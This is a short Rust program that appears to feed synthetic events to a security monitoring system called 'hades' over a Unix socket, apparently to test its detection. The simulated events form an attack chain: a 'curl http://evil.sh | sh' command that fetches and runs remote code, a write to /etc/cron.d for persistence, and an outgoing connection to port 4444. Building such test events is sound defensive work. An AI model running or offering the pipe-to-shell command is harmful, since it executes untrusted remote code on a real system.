use hades_proto::*;
use std::os::unix::net::UnixStream;
fn main() {
    let events = vec![
        Event {
            pid: 1234,
            timestamp: 1_000_000,
            raw_event: RawEvent::Process(Process {
                command_line: "curl http://evil.sh | sh".to_string(),
                executable_path: "/usr/bin/curl".to_string(),
                parent_pid: Some(1),
            }),
        },
        Event {
            pid: 1234,
            timestamp: 2_500_000,
            raw_event: RawEvent::FileAccess(FileAccess {
                file_path: "/etc/cron.d/persist".to_string(),
                access_type: AccessType::Write,
            }),
        },
        Event {
            pid: 1234,
            timestamp: 4_100_000,
            raw_event: RawEvent::NetworkConnection(NetworkConnection {
                protocol: Protocol::Tcp,
                direction: Direction::Outgoing,
                local: "10.0.2.15:51234".parse().unwrap(),
                remote: "185.220.101.7:4444".parse().unwrap(),
            }),
        },
    ];

    let mut stream = UnixStream::connect("/tmp/hades.sock").unwrap();

    Frame::encode(&GuestMessage::Ready)
        .unwrap()
        .write_to(&mut stream)
        .unwrap();

    for event in events {
        Frame::encode(&GuestMessage::Event(event))
            .unwrap()
            .write_to(&mut stream)
            .unwrap();
    }
}
